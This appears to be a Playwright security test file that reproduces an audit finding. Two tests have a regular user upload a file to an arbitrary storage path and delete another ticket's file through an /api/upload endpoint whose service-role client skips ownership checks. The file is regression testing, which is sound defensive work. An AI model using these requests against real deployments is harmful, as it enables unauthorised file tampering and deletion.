import { test, expect } from '@playwright/test';
import { createClient } from '@supabase/supabase-js';
import { LoginPage } from '../page-objects/login.page';
import { testUsers, getTestUser } from '../fixtures/test-users';
import {
  createTestUser,
  deleteTestUsersByEmails,
} from '../helpers/database.helper';

const SUPABASE_URL = process.env.NEXT_PUBLIC_SUPABASE_URL || '';
const SUPABASE_SECRET_KEY = process.env.SUPABASE_SECRET_KEY || '';

const BUCKET = 'attachments';
const RUN_ID = Date.now().toString();

const makeSecretClient = () =>
  createClient(SUPABASE_URL, SUPABASE_SECRET_KEY, {
    auth: { autoRefreshToken: false, persistSession: false },
  });

/**
 * Check whether a storage object exists at the given path (uses the secret
 * client so we can bypass RLS for verification — this is NOT a user-facing
 * capability, it is only used to confirm the upload/delete happened).
 */
async function checkObject(path: string): Promise<{ exists: boolean; content: string | null }> {
  const secretClient = makeSecretClient();
  const { data, error } = await secretClient.storage.from(BUCKET).download(path);
  if (error || !data) {
    return { exists: false, content: null };
  }
  const content = await data.text();
  return { exists: true, content };
}

test.describe('HIGH-8 — Storage API bypass: service-role client + unvalidated path', () => {
  let loginPage: LoginPage;

  test.beforeAll(async () => {
    await createTestUser(getTestUser('admin'));
    await createTestUser(getTestUser('regularUser'));
  });

  test.afterAll(async () => {
    await deleteTestUsersByEmails(Object.values(testUsers).map((u) => u.email));
  });

  test.beforeEach(async ({ page }) => {
    loginPage = new LoginPage(page);
  });

  test('regular user can upload a file at an arbitrary path not belonging to their ticket (path unvalidated + service-role client bypasses storage RLS)', async ({ page }) => {
    const attacker = getTestUser('regularUser');
    await loginPage.loginWithTestUser(attacker);

    const fakeFile = Buffer.from('FAKE PNG BY ATTACKER');
    const targetPath = `tickets/deadbeef-0000-0000-0000-${RUN_ID}/attacker-controlled.png`;

    const res = await page.request.post('/api/upload', {
      multipart: {
        file: {
          name: 'evil.png',
          mimeType: 'image/png',
          buffer: fakeFile,
        },
        path: targetPath,
      },
    });

    expect(res.status(), `upload should succeed (got ${res.status()}: ${await res.text()})`).toBe(200);
    const body = await res.json();
    expect(body.path).toBe(targetPath);

    const check = await checkObject(targetPath);
    expect(check.exists, 'file was uploaded to arbitrary path').toBe(true);
    expect(check.content).toBe('FAKE PNG BY ATTACKER');

    await page.goto('/logout');
  });

  test('regular user can DELETE a file at an arbitrary path via /api/upload DELETE (service-role client bypasses storage RLS ownership check)', async ({ page }) => {
    const attacker = getTestUser('regularUser');
    await loginPage.loginWithTestUser(attacker);

    const victimPath = `tickets/victim-ticket-${RUN_ID}/secret-file.png`;

    // Precondition: upload a file as the "victim" via secret client.
    const secretClient = makeSecretClient();
    const { error: upErr } = await secretClient.storage
      .from(BUCKET)
      .upload(victimPath, Buffer.from('VICTIM SECRET DATA'), {
        contentType: 'image/png',
        upsert: true,
      });
    expect(upErr).toBeNull();

    const before = await checkObject(victimPath);
    expect(before.exists, 'precondition: victim file exists').toBe(true);

    // Attacker deletes it via the DELETE endpoint — no ownership check.
    const res = await page.request.delete('/api/upload', {
      multipart: {
        paths: victimPath,
      },
    });

    expect(res.status(), `delete should succeed (got ${res.status()}: ${await res.text()})`).toBe(200);

    const after = await checkObject(victimPath);
    expect(after.exists, 'file was deleted by attacker without owning it').toBe(false);

    await page.goto('/logout');
  });
});
